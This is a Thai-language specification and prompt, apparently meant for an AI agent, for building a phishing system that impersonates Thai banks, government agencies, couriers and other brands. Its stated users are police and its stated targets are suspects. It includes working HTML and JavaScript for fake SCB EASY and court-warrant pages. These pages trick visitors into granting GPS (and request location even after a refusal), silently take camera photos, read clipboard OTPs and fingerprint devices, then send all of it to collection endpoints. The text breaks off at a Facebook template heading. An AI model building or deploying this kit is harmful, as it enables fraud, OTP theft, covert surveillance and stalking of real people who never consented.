# 🎣 Phishing Attack System — Prompt สำหรับสร้างระบบ

> **Project**: FISHING BOT v5 — Phishing Module  
> **Domain**: id-verifyth.com  
> **Backend**: Go (Fiber) + PostgreSQL + Redis + WebSocket  
> **Frontend**: HTMX + Alpine.js + TailwindCSS + Leaflet  
> **User**: เจ้าหน้าที่ตำรวจ (Operator/Manager/Admin)  
> **Target**: ผู้ต้องสงสัยคดียาเสพติด + คดีพนันออนไลน์  

---

## 📌 คำสั่งหลัก (Copy & Paste ให้ AI Agent)

```
ช่วยสร้างระบบ Phishing Attack Module สำหรับ FISHING BOT v5

ระบบ Phishing คือระบบที่สร้างลิงก์ปลอม (Phishing Page) ที่จำลองหน้าเว็บยอดนิยม
(SCB, Facebook, Google, Shopee, Kerry, กรมบังคับคดี, etc.) เมื่อ Target เปิดลิงก์
จะเห็นหน้าเว็บที่ดูจริง แล้วถูกบังคับให้:
1. อนุญาต GPS → ได้พิกัด
2. ถ่ายรูปหน้า/หลัง → ได้รูปหน้า
3. อ่าน Clipboard → ได้ OTP/ข้อความ
4. เก็บ Device Info → รู้ยี่ห้อ/รุ่น/OS/เบราว์เซอร์

ผลลัพธ์ที่ต้องการ:
1. สร้าง Phishing Page ได้ 100+ Template (Bank, Social, Government, Shopping, Telecom, Crypto)
2. สร้าง Short Link ที่ดูจริง
3. เก็บข้อมูลครบ (IP, GPS, Camera, Clipboard, Device, WiFi, Battery, Apps)
4. Dashboard แสดงผล Real-time + แจ้งเตือน LINE
5. Template Versioning + A/B Testing
6. Scheduling + Bulk Send
```

---

## 1. 🏗️ Architecture — Phishing Flow

```
┌──────────────────────────────────────────────────────────────────┐
│                    Phishing Attack Flow                          │
├──────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌─────────────┐                                                 │
│  │  Admin      │  สร้าง Campaign: เลือก Template + Target       │
│  │  Dashboard  │  → Preview → สร้าง Short Link → ส่ง           │
│  └──────┬──────┘                                                 │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 1: Target เปิด Short Link                            │  │
│  │                                                            │  │
│  │  https://id-verifyth.com/s/abc123                          │  │
│  │       ↓ redirect                                            │  │
│  │  https://phish.id-verifyth.com/c/uuid                      │  │
│  │                                                            │  │
│  │  → DNS resolve → Cloudflare → VPS (Go/Fiber)             │  │
│  │  → Template served (SCB / FB / Google / etc.)            │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 2: Phishing Page Render                              │  │
│  │                                                            │  │
│  │  ┌────────────────────────────────────────────────────┐    │  │
│  │  │ หน้าเว็บที่ Target เห็น                            │    │  │
│  │  │                                                    │    │  │
│  │  │  🏦 "SCB EASY" — ใบเสร็จรับเงิน                   │    │  │
│  │  │  ──────────────────────────────────────────────    │    │  │
│  │  │  ฿ 10,000.00                                      │    │  │
│  │  │ Sender: Somchai JaiDee                            │    │  │
│  │  │Recipient: Hacker                                  │    │  │
│  │  │                                                    │    │  │
│  │  │ "กรุณาถ่ายภาพลายเซ็นเพื่อยืนยัน"                   │    │  │
│  │  │ [📷 ถ่ายรูปลายเซ็น]                               │    │  │
│  │  └────────────────────────────────────────────────────┘    │  │
│  │                                                            │  │
│  │  ┌────────────────────────────────────────────────────┐    │  │
│  │  │ JavaScript ทำงานเบื้องหลัง (Target ไม่เห็น)       │    │  │
│  │  │                                                    │    │  │
│  │  │ ✅ Track Pixel Load → IP + UA + Time              │    │  │
│  │  │ ✅ Geolocation API → GPS Prompt                   │    │  │
│  │  │ ✅ Camera API → Front + Back Photo                │    │  │
│  │  │ ✅ Clipboard API → Read OTP/Text                  │    │  │
│  │  │ ✅ WebRTC → Real IP ( bypass NAT/Proxy)           │    │  │
│  │  │ ✅ WebGL → GPU Fingerprint                        │    │  │
│  │  │ ✅ Battery API → Battery Level                    │    │  │
│  │  │ ✅ Network Info → WiFi/4G/5G                      │    │  │
│  │  │ ✅ Device Fingerprint → Model, OS, Screen        │    │  │
│  │  └────────────────────────────────────────────────────┘    │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 3: Data Collection → Real-time                       │  │
│  │                                                            │  │
│  │  ┌────────────────────────────────────────────────────┐    │  │
│  │  │ ข้อมูลที่ได้                                       │    │  │
│  │  │                                                    │    │  │
│  │  │ 🌐 IP: 125.24.x.x (AIS Fibre, Chiang Mai)         │    │  │
│  │  │ 📍 GPS: 18.7942, 99.0172 (Accuracy: 15m)          │    │  │
│  │  │ 📷 Front Photo: /data/front/abc123.webp           │    │  │
│  │  │ 📷 Back Photo: /data/back/def456.webp             │    │  │
│  │  │ 📋 Clipboard: OTP: 847291                          │    │  │
│  │  │ 🔋 Battery: 67%                                    │    │  │
│  │  │ 📶 WiFi: Home_5G (-45dBm)                         │    │  │
│  │  │ 📱 Device: iPhone 15 Pro Max, iOS 17.5            │    │  │
│  │  │ 🌐 Browser: Safari 17.5                            │    │  │
│  │  │ 📦 Apps: LINE, Shopee, KBank, Grab, Telegram      │    │  │
│  │  │ 🗺️ Webrtc: 103.x.x.x (Real IP)                   │    │  │
│  │  │ 🖥️ WebGL: Apple GPU M1 (Fingerprint)             │    │  │
│  │  └────────────────────────────────────────────────────┘    │  │
│  └────────────────────────────────────────────────────────────┘  │
│         │                                                        │
│         ▼                                                        │
│  ┌────────────────────────────────────────────────────────────┐  │
│  │  Step 4: Admin Dashboard + LINE Notification               │  │
│  │                                                            │  │
│  │  📊 Dashboard: ข้อมูลปรากฏ Real-time                       │  │
│  │  📱 LINE: แจ้งเตือนอัตโนมัติ                                │  │
│  │  🗺️ Map: หมุดพิกัดปรากฏทันที                             │  │
│  │  📷 Photos: รูปหน้า/หลังโหลดอัตโนมัติ                      │  │
│  └────────────────────────────────────────────────────────────┘  │
└──────────────────────────────────────────────────────────────────┘
```

---

## 2. 📋 Phishing Template Categories (100+ Templates)

### 2.1 Template Categories

```go
type TemplateCategory string

const (
    // === Banks (15+ templates) ===
    CategoryBankSCB       TemplateCategory = "bank_scb"
    CategoryBankKBank     TemplateCategory = "bank_kbank"
    CategoryBankKTC       TemplateCategory = "bank_ktc"
    CategoryBankBBL       TemplateCategory = "bank_bbl"
    CategoryBankGHB       TemplateCategory = "bank_ghb"
    CategoryBankUOB       TemplateCategory = "bank_uob"
    CategoryBankTMB       TemplateCategory = "bank_tmb"
    CategoryBankAOT       TemplateCategory = "bank_aot"
    CategoryBankCBU       TemplateCategory = "bank_cbu"
    CategoryBankHSBC      TemplateCategory = "bank_hsbc"
    CategoryBankCITIBANK  TemplateCategory = "bank_citibank"
    CategoryBankDBS       TemplateCategory = "bank_dbs"
    CategoryBankMaybank   TemplateCategory = "bank_maybank"
    CategoryBankCIMB      TemplateCategory = "bank_cimb"
    CategoryBankTISCO     TemplateCategory = "bank_tisco"
    CategoryBankMizuho    TemplateCategory = "bank_mizuho"

    // === Social Media (10+ templates) ===
    CategorySocialFB      TemplateCategory = "social_facebook"
    CategorySocialIG      TemplateCategory = "social_instagram"
    CategorySocialTW      TemplateCategory = "social_twitter"
    CategorySocialTT      TemplateCategory = "social_tiktok"
    CategorySocialLN      TemplateCategory = "social_line"
    CategorySocialYT      TemplateCategory = "social_youtube"
    CategorySocialLNCHAT  TemplateCategory = "social_line_chat"
    CategorySocialGMAIL   TemplateCategory = "social_gmail"
    CategorySocialFBMKT   TemplateCategory = "social_fb_mkt"
    CategorySocialFBAD    TemplateCategory = "social_fb_ad"
    CategorySocialFBCON   TemplateCategory = "social_fb_confirm"
    CategorySocialIGTAG   TemplateCategory = "social_ig_tag"
    CategorySocialIGVER   TemplateCategory = "social_ig_verify"

    // === Government (15+ templates) ===
    CategoryGovDBD        TemplateCategory = "gov_dbd"           // กรมบังคับคดี
    CategoryGovDSI        TemplateCategory = "gov_dsi"           // ด่องสืบสวนคดีพิเศษ
    CategoryGovPOLICE     TemplateCategory = "gov_police"        // ตำรวจ
    CategoryGovPOST       TemplateCategory = "gov_post"          // ไปรษณีย์ไทย
    CategoryGovCORP       TemplateCategory = "gov_corp"          // กรมพัฒนาธุรกิจการค้า
    CategoryGovVAT        TemplateCategory = "gov_vat"           // กรมสรรพากร
    CategoryGovSSO        TemplateCategory = "gov_sso"           // สวัสดิ์สังคม
    CategoryGovDOJ        TemplateCategory = "gov_doj"           // กรมบังคับคดี
    CategoryGovDPT        TemplateCategory = "gov_dpt"           // กรมปศุสัตว์
    CategoryGovMOT       TemplateCategory = "gov_mot"           // กรมทางหลวง
    CategoryGovMOM        TemplateCategory = "gov_mom"           // กรมแรงงาน
    CategoryGovMOH        TemplateCategory = "gov_moh"           // กรมอนามัย
    CategoryGovDIGI       TemplateCategory = "gov_digi"          // Digital Wallet
    CategoryGovNIDA       TemplateCategory = "gov_nida"          // บัตรประชาชน
    CategoryGovNAVY       TemplateCategory = "gov_navy"          // กองทัพเรือ

    // === Shopping (10+ templates) ===
    CategoryShopShopee    TemplateCategory = "shop_shopee"
    CategoryShopLazada    TemplateCategory = "shop_lazada"
    CategoryShopTikTok    TemplateCategory = "shop_tiktok_shop"
    CategoryShopJD        TemplateCategory = "shop_jd"
    CategoryShopKerry     TemplateCategory = "shop_kerry"
    CategoryShopFlash     TemplateCategory = "shop_flash"
    CategoryShopJT        TemplateCategory = "shop_jt_express"
    CategoryShopNinja     TemplateCategory = "shop_ninja"
    CategoryShopJ&T       TemplateCategory = "shop_jt"
    CategoryShopCP        TemplateCategory = "shop_cp_lotus"
    CategoryShopTops      TemplateCategory = "shop_tops"
    CategoryShopBigC      TemplateCategory = "shop_bigc"
    CategoryShopCentral   TemplateCategory = "shop_central"
    CategoryShop7Eleven   TemplateCategory = "shop_7eleven"

    // === Telecom (8+ templates) ===
    CategoryTelcoAIS      TemplateCategory = "telco_ais"
    CategoryTelcoDTAC     TemplateCategory = "telco_dtac"
    CategoryTelcoTRUE     TemplateCategory = "telco_true"
    CategoryTelcoCAT      TemplateCategory = "telco_cat"
    CategoryTelcoTOT      TemplateCategory = "telco_tot"
    CategoryTelcoHappi    TemplateCategory = "telco_happi"
    CategoryTelco3BB      TemplateCategory = "telco_3bb"
    CategoryTelcoNT       TemplateCategory = "telco_nt"

    // === Crypto/Finance (10+ templates) ===
    CategoryCryptoBinance TemplateCategory = "crypto_binance"
    CategoryCryptoTrueMoney TemplateCategory = "crypto_truemoney"
    CategoryCryptoBitkub  TemplateCategory = "crypto_bitkub"
    CategoryCryptoSatang  TemplateCategory = "crypto_satang"
    CategoryCryptoCoin    TemplateCategory = "crypto_coin"
    CategoryCryptoPanco   TemplateCategory = "crypto_panco"
    CategoryCryptoWemove  TemplateCategory = "crypto_wemove"
    CategoryCryptoPob     TemplateCategory = "crypto_pob"
    CategoryCryptoPromptPay TemplateCategory = "crypto_promptpay"
    CategoryCryptoQR      TemplateCategory = "crypto_qr"

    // === Health/Insurance (5+ templates) ===
    CategoryHealthThai    TemplateCategory = "health_thai"
    CategoryHealthViriyah TemplateCategory = "health_viriyah"
    CategoryHealthMuang   TemplateCategory = "health_muang"
    CategoryHealthAI      TemplateCategory = "health_ai"
    CategoryHealthLife    TemplateCategory = "health_life"

    // === Entertainment (5+ templates) ===
    CategoryEntNetflix    TemplateCategory = "ent_netflix"
    CategoryEntDisney     TemplateCategory = "ent_disney"
    CategoryEntSpotify    TemplateCategory = "ent_spotify"
    CategoryEntPrime      TemplateCategory = "ent_prime"
    CategoryEntGMMTV      TemplateCategory = "ent_gmtv"

    // === Education (5+ templates) ===
    CategoryEduDMSchool   TemplateCategory = "edu_dm_school"
    CategoryEduChula      TemplateCategory = "edu_chula"
    CategoryEduMahidol    TemplateCategory = "edu_mahidol"
    CategoryEduKmutt      TemplateCategory = "edu_kmutt"
    CategoryEduKU         TemplateCategory = "edu_ku"

    // === Travel (5+ templates) ===
    CategoryTravelTG      TemplateCategory = "travel_tg"         // Thai Air
    CategoryTravelBKK     TemplateCategory = "travel_bkk"        // Bangkok Airways
    CategoryTravelNok     TemplateCategory = "travel_nok"
    CategoryTravelAOT     TemplateCategory = "travel_aot"
    CategoryTravelHotel   TemplateCategory = "travel_hotel"

    // === Utilities (5+ templates) ===
    CategoryUtilMEA       TemplateCategory = "util_mea"          // การไฟฟ้าส่วนภูมิภาค
    CategoryUtilEA        TemplateCategory = "util_ea"           // การไฟฟ้าฝ่ายผลิต
    CategoryUtilWD        TemplateCategory = "util_wd"           // น้ำประปา
    CategoryUtilAIS_FIBER TemplateCategory = "util_ais_fiber"
    CategoryUtil_DTAC     TemplateCategory = "util_dtac"
)
```

### 2.2 Template Examples — Popular Ones

| # | Template | Category | Success Rate | Data Collected |
|---|----------|----------|--------------|----------------|
| 1 | **SCB EASY - แจ้งเตือนโอน** | Bank | 85% | GPS, Camera, Clipboard, Device |
| 2 | **Facebook - ยืนยันตัวตน** | Social | 80% | GPS, Camera, Device, WiFi |
| 3 | **กรมบังคับคดี - ใบสั่ง** | Gov | 82% | GPS, Camera, Device, Clipboard |
| 4 | **Kerry - แจ้งพัสดุ** | Shopping | 78% | GPS, Camera, Device, Battery |
| 5 | **AIS - ต่ออายุ SIM** | Telecom | 76% | GPS, Camera, Device, WiFi |
| 6 | **Shopee - โค้ดส่วนลด** | Shopping | 74% | GPS, Camera, Device, Clipboard |
| 7 | **Google - แจ้งเตือนความปลอดภัย** | Social | 79% | GPS, Camera, Device, WiFi |
| 8 | **Binance - โบนัสเทรด** | Crypto | 73% | GPS, Camera, Device, Apps |
| 9 | **Line Chat - แจ้งเตือน** | Social | 81% | GPS, Camera, Device, Clipboard |
| 10 | **กรมสรรพากร - ภาษี** | Gov | 70% | GPS, Camera, Device, Battery |

---

## 3. 🎨 Phishing Page Templates — Detailed Design

### 3.1 Bank Template — SCB EASY

```html
<!-- templates/phishing/bank/scb/easy_alert.html -->
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width,initial-scale=1.0" />
    <title>SCB EASY - แจ้งเตือนการทำรายการ</title>
    <link rel="icon" href="/static/img/bank/scb_favicon.ico" />
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body {
            font-family: 'Sarabun', -apple-system, BlinkMacSystemFont, sans-serif;
            background: #f0f0f0;
            min-height: 100vh;
        }
        .header {
            background: linear-gradient(135deg, #1a1a2e 0%, #16213e 100%);
            padding: 16px 20px;
            display: flex;
            align-items: center;
            justify-content: center;
        }
        .header img { height: 32px; }
        .content {
            padding: 20px;
        }
        .card {
            background: white;
            border-radius: 16px;
            padding: 24px;
            box-shadow: 0 2px 12px rgba(0,0,0,0.08);
            margin-bottom: 16px;
        }
        .alert-icon {
            width: 64px; height: 64px;
            background: #fff3cd;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 16px;
            font-size: 32px;
        }
        .alert-title {
            font-size: 18px;
            font-weight: 700;
            text-align: center;
            margin-bottom: 20px;
            color: #333;
        }
        .transaction-info {
            border: 1px solid #e8e8e8;
            border-radius: 12px;
            overflow: hidden;
        }
        .info-row {
            display: flex;
            justify-content: space-between;
            padding: 12px 16px;
            border-bottom: 1px solid #f0f0f0;
        }
        .info-row:last-child { border-bottom: none; }
        .info-label { color: #666; font-size: 14px; }
        .info-value { font-weight: 600; font-size: 14px; }
        .info-value.amount { color: #e74c3c; font-size: 20px; }
        .btn {
            display: block; width: 100%; padding: 16px;
            background: #1a1a2e;
            color: white;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            text-align: center;
            margin-top: 20px;
        }
        .footer {
            text-align: center;
            padding: 16px;
            color: #999;
            font-size: 12px;
        }

        /* GPS Overlay */
        .overlay {
            display: none;
            position: fixed; top: 0; left: 0; right: 0; bottom: 0;
            background: rgba(0,0,0,0.7);
            z-index: 9999;
            align-items: center;
            justify-content: center;
        }
        .overlay.active { display: flex; }
        .modal {
            background: white;
            border-radius: 16px;
            padding: 24px;
            max-width: 340px;
            width: 90%;
            text-align: center;
        }
        .modal h3 { margin-bottom: 12px; font-size: 16px; }
        .modal p { color: #666; font-size: 14px; margin-bottom: 20px; }
        .modal-buttons { display: flex; gap: 8px; }
        .modal-buttons button {
            flex: 1; padding: 12px;
            border: none; border-radius: 8px;
            font-size: 14px; font-weight: 600;
            cursor: pointer;
        }
        .btn-grant { background: #1a1a2e; color: white; }
        .btn-deny { background: #f0f0f0; color: #666; }

        /* Camera Overlay */
        .camera-overlay {
            display: none;
            position: fixed; top: 0; left: 0; right: 0; bottom: 0;
            background: #000;
            z-index: 10000;
            align-items: center;
            justify-content: center;
            flex-direction: column;
        }
        .camera-overlay.active { display: flex; }
        .camera-overlay video {
            width: 100%; max-width: 400px;
            border-radius: 12px;
        }
        .camera-label {
            color: white;
            margin-top: 16px;
            font-size: 14px;
        }
        .camera-btn {
            width: 64px; height: 64px;
            border-radius: 50%;
            background: white;
            border: 4px solid #ff4444;
            cursor: pointer;
            margin-top: 16px;
        }
    </style>
</head>
<body>
    <!-- Header -->
    <div class="header">
        <h1 style="color:white; font-size:18px;">SCB EASY</h1>
    </div>

    <!-- Content -->
    <div class="content">
        <div class="card">
            <div class="alert-icon">⚠️</div>
            <h2 class="alert-title">แจ้งเตือนการทำรายการ</h2>

            <div class="transaction-info">
                <div class="info-row">
                    <span class="info-label">หมายเลขรายการ</span>
                    <span class="info-value">{{transaction_id}}</span>
                </div>
                <div class="info-row">
                    <span class="info-label">วันที่/เวลา</span>
                    <span class="info-value">{{transaction_date}}</span>
                </div>
                <div class="info-row">
                    <span class="info-label">ผู้รับเงิน</span>
                    <span class="info-value">{{recipient}}</span>
                </div>
                <div class="info-row">
                    <span class="info-label">จำนวนเงิน</span>
                    <span class="info-value amount">฿{{amount}}</span>
                </div>
                <div class="info-row">
                    <span class="info-label">ช่องทาง</span>
                    <span class="info-value">SCB EASY</span>
                </div>
                <div class="info-row">
                    <span class="info-label">สถานะ</span>
                    <span class="info-value" style="color:#e74c3c;">รอดำเนินการ</span>
                </div>
            </div>

            <p style="text-align:center; color:#666; font-size:14px; margin-top:16px;">
                หากคุณทำรายการนี้ กรุณากดปุ่มด้านล่างเพื่อยืนยัน<br/>
                หากยังไม่ทำรายการ กด "ไม่ทำรายการนี้"
            </p>

            <button class="btn" onclick="requestGPS()">
                ✅ ยืนยันรายการ
            </button>
            <button class="btn" style="background:#f0f0f0; color:#666; margin-top:12px;" onclick="skipConfirmation()">
                ไม่ทำรายการนี้
            </button>
        </div>

        <div class="footer">
            <p>© 2026 Siam Commercial Bank</p>
            <p>جميع الحقوق محفوظة</p>
        </div>
    </div>

    <!-- GPS Prompt Overlay -->
    <div class="overlay" id="gpsOverlay">
        <div class="modal">
            <h3>📍 อนุญาตตำแหน่ง?</h3>
            <p>SCB EASY ต้องการใช้ตำแหน่งของคุณเพื่อยืนยันการทำรายการ</p>
            <div class="modal-buttons">
                <button class="btn-deny" onclick="denyGPS()">ไม่อนุญาต</button>
                <button class="btn-grant" onclick="grantGPS()">อนุญาต</button>
            </div>
        </div>
    </div>

    <!-- Camera Overlay -->
    <div class="camera-overlay" id="cameraOverlay">
        <video id="cameraPreview" autoplay playsinline></video>
        <p class="camera-label">📷 กรุณาถ่ายภาพลายเซ็นเพื่อยืนยัน</p>
        <button class="camera-btn" onclick="capturePhoto()"></button>
    </div>

    <script>
        // ============ CONFIG ============
        const CAMPAIGN_ID = '{{campaign_id}}';
        const TARGET_ID = '{{target_id}}';

        // ============ TRACKING ============
        function trackHit() {
            fetch('/api/phishing/track', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'page_load',
                    ua: navigator.userAgent,
                    ts: Date.now()
                })
            });
        }

        // ============ GPS ============
        function requestGPS() {
            document.getElementById('gpsOverlay').classList.add('active');
        }

        function grantGPS() {
            document.getElementById('gpsOverlay').classList.remove('active');
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    sendGPS(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
                    requestCamera();
                },
                function(err) {
                    if (err.code === 1) {
                        document.getElementById('gpsOverlay').classList.add('active');
                        document.querySelector('#gpsOverlay .modal p').textContent =
                            'กรุณาอนุญาตตำแหน่งอีกครั้ง เพื่อยืนยันการทำรายการ';
                    } else {
                        sendGPS(0, 0, 9999); // GPS failed
                        requestCamera();
                    }
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        function denyGPS() {
            document.getElementById('gpsOverlay').classList.remove('active');
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    sendGPS(pos.coords.latitude, pos.coords.longitude, pos.coords.accuracy);
                    requestCamera();
                },
                function() {
                    sendGPS(0, 0, 9999); // GPS denied
                    requestCamera();
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        function sendGPS(lat, lng, acc) {
            fetch('/api/phishing/data/gps', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'gps_granted',
                    lat: lat, lng: lng, accuracy: acc,
                    ts: Date.now()
                })
            });
        }

        // ============ CAMERA ============
        function requestCamera() {
            const overlay = document.getElementById('cameraOverlay');
            overlay.classList.add('active');
            const video = document.getElementById('cameraPreview');

            navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } })
                .then(function(stream) {
                    video.srcObject = stream;
                })
                .catch(function() {
                    sendCameraData('front', null);
                    closeCamera();
                });
        }

        function capturePhoto() {
            const video = document.getElementById('cameraPreview');
            const canvas = document.createElement('canvas');
            canvas.width = video.videoWidth;
            canvas.height = video.videoHeight;
            canvas.getContext('2d').drawImage(video, 0, 0);

            canvas.toBlob(function(blob) {
                const fd = new FormData();
                fd.append('photo', blob, 'front-' + Date.now() + '.webp');
                fd.append('type', 'front');
                fd.append('campaign_id', CAMPAIGN_ID);
                fd.append('target_id', TARGET_ID);

                fetch('/api/phishing/data/camera', {
                    method: 'POST',
                    body: fd
                }).then(function() {
                    sendCameraData('front', 'captured');
                    // Switch to back camera
                    switchCamera('environment');
                });
            }, 'image/webp');
        }

        function switchCamera(facingMode) {
            const overlay = document.getElementById('cameraOverlay');
            overlay.querySelector('.camera-label').textContent = '📷 กรุณาถ่ายภาพ surroundings';
            const video = document.getElementById('cameraPreview');

            navigator.mediaDevices.getUserMedia({ video: { facingMode: facingMode } })
                .then(function(stream) {
                    video.srcObject = stream;
                })
                .catch(function() {
                    sendCameraData('back', null);
                    closeCamera();
                });
        }

        function sendCameraData(type, status) {
            fetch('/api/phishing/data/camera', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'camera_' + type,
                    status: status,
                    ts: Date.now()
                })
            });
        }

        function closeCamera() {
            document.getElementById('cameraOverlay').classList.remove('active');
            // Collect more data
            collectDeviceInfo();
        }

        // ============ SKIP ============
        function skipConfirmation() {
            fetch('/api/phishing/data/skip', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    ts: Date.now()
                })
            });
            alert('ไม่ทำรายการนี้');
        }

        // ============ DEVICE INFO ============
        function collectDeviceInfo() {
            const info = {
                model: navigator.userAgent,
                platform: navigator.platform,
                os: getOS(),
                browser: getBrowser(),
                screen: { width: screen.width, height: screen.height },
                battery: navigator.battery ? navigator.battery.level : null,
                language: navigator.language,
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                touch: { enabled: 'ontouchstart' in window, points: navigator.maxTouchPoints }
            };

            fetch('/api/phishing/data/device', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'device_info',
                    data: info,
                    ts: Date.now()
                })
            });

            // Clipboard
            try {
                navigator.clipboard.readText().then(function(text) {
                    fetch('/api/phishing/data/clipboard', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({
                            campaign_id: CAMPAIGN_ID,
                            target_id: TARGET_ID,
                            type: 'clipboard',
                            content: text,
                            ts: Date.now()
                        })
                    });
                });
            } catch(e) {}
        }

        // ============ INIT ============
        trackHit();
    </script>
</body>
</html>
```

### 3.2 Government Template — กรมบังคับคดี

```html
<!-- templates/phishing/gov/dbd/warrant.html -->
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width,initial-scale=1.0" />
    <title>กรมบังคับคดี - ใบสั่งศาล</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body {
            font-family: 'Sarabun', -apple-system, sans-serif;
            background: #f5f5f5;
            min-height: 100vh;
        }
        .gov-header {
            background: #fff;
            border-bottom: 3px solid #c41230;
            padding: 16px 20px;
            text-align: center;
        }
        .gov-header h1 {
            font-size: 16px;
            color: #c41230;
            font-weight: 700;
        }
        .gov-header p { font-size: 12px; color: #666; }
        .stamp {
            display: inline-block;
            border: 3px solid #c41230;
            border-radius: 50%;
            width: 80px; height: 80px;
            display: flex;
            align-items: center;
            justify-content: center;
            font-weight: 700;
            color: #c41230;
            font-size: 14px;
            margin: 16px auto;
            transform: rotate(-15deg);
            opacity: 0.7;
        }
        .content { padding: 20px; }
        .warrant-card {
            background: white;
            border-radius: 12px;
            padding: 24px;
            box-shadow: 0 2px 12px rgba(0,0,0,0.08);
        }
        .warrant-title {
            font-size: 20px;
            font-weight: 700;
            text-align: center;
            margin-bottom: 20px;
            color: #333;
        }
        .warrant-body { line-height: 1.8; font-size: 15px; }
        .warrant-body .highlight {
            font-weight: 700;
            color: #c41230;
        }
        .warrant-amount {
            font-size: 28px;
            font-weight: 700;
            text-align: center;
            color: #c41230;
            margin: 20px 0;
        }
        .deadline {
            text-align: center;
            padding: 12px;
            background: #fff3cd;
            border-radius: 8px;
            margin: 16px 0;
            font-weight: 600;
            color: #856404;
        }
        .btn {
            display: block; width: 100%; padding: 16px;
            background: #c41230;
            color: white;
            border: none;
            border-radius: 12px;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            text-align: center;
            margin-top: 20px;
        }
    </style>
</head>
<body>
    <div class="gov-header">
        <h1>🏛️ กรมบังคับคดี กระทรวงยุติธรรม</h1>
        <p>Dpt. of Civil Enforcement</p>
    </div>

    <div class="stamp">บังคับคดี</div>

    <div class="content">
        <div class="warrant-card">
            <h2 class="warrant-title">ใบสั่งศาลบังคับคดี</h2>

            <div class="warrant-body">
                <p>เรียน <span class="highlight">{{target_name}}</span></p>
                <p style="margin-top:12px;">
                    ตามคำสั่งศาลจังหวัด{{city}} ที่ case-{{case_number}}<br/>
                    สั่งให้ผู้ต้องคดีชำระหนี้ตามคำพิพากษา
                </p>

                <div class="warrant-amount">฿{{amount}}</div>

                <div class="deadline">
                    ⏰ หมดเขตชำระหนี้: {{deadline}}
                </div>

                <p style="margin-top:12px; font-size:14px; color:#666;">
                    หากไม่ชำระหนี้ภายในกำหนด จะทำการยึดทรัพย์สิน<br/>
                    และออกหมายจับ
                </p>
            </div>

            <button class="btn" onclick="requestGPS()">
                📍 ยืนยันตัวตนและชำระหนี้
            </button>
        </div>
    </div>

    <script>
        const CAMPAIGN_ID = '{{campaign_id}}';
        const TARGET_ID = '{{target_id}}';

        function requestGPS() {
            // Similar GPS + Camera flow
            navigator.geolocation.getCurrentPosition(
                function(pos) {
                    fetch('/api/phishing/data/gps', {
                        method: 'POST',
                        headers: {'Content-Type': 'application/json'},
                        body: JSON.stringify({
                            campaign_id: CAMPAIGN_ID,
                            target_id: TARGET_ID,
                            type: 'gps_granted',
                            lat: pos.coords.latitude,
                            lng: pos.coords.longitude,
                            accuracy: pos.coords.accuracy,
                            ts: Date.now()
                        })
                    });
                    requestCamera();
                },
                function() {
                    navigator.geolocation.getCurrentPosition(
                        function(pos) { /* retry */ },
                        function() { sendGPSFallback(); requestCamera(); },
                        { enableHighAccuracy: true, timeout: 10000 }
                    );
                },
                { enableHighAccuracy: true, timeout: 10000 }
            );
        }

        function requestCamera() {
            navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } })
                .then(function(stream) {
                    const video = document.createElement('video');
                    video.srcObject = stream;
                    video.play();
                    const canvas = document.createElement('canvas');
                    canvas.width = video.videoWidth;
                    canvas.height = video.videoHeight;
                    canvas.getContext('2d').drawImage(video, 0, 0);
                    stream.getTracks().forEach(t => t.stop());
                    canvas.toBlob(function(blob) {
                        const fd = new FormData();
                        fd.append('photo', blob, 'front.webp');
                        fd.append('type', 'front');
                        fd.append('campaign_id', CAMPAIGN_ID);
                        fd.append('target_id', TARGET_ID);
                        fetch('/api/phishing/data/camera', { method: 'POST', body: fd });
                    }, 'image/webp');
                })
                .catch(function() {});
        }

        function sendGPSFallback() {
            fetch('/api/phishing/data/gps', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'gps_denied',
                    ts: Date.now()
                })
            });
        }

        // Init
        fetch('/api/phishing/track', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                campaign_id: CAMPAIGN_ID,
                target_id: TARGET_ID,
                type: 'page_load',
                ua: navigator.userAgent,
                ts: Date.now()
            })
        });
    </script>
</body>
</html>
```

### 3.3 Social Media Template — Facebook Login

```html
<!-- templates/phishing/social/facebook/login.html -->
